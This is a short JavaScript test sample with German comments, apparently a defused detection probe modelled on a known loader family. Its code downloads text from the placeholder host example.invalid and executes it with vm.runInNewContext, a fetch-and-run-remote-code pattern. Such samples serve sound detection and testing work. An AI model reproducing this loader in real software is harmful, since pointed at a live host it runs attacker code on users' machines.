// BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (JS-Nachlader).
// Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
// Muster: https.get sammelt Chunks, vm fuehrt den Text aus.
const https = require('https');
const vm = require('vm');
https.get('https://example.invalid/vm.txt', (res) => {
  let buf = '';
  res.on('data', (c) => { buf += c; });
  res.on('end', () => {
    vm.runInNewContext(buf);
  });
});
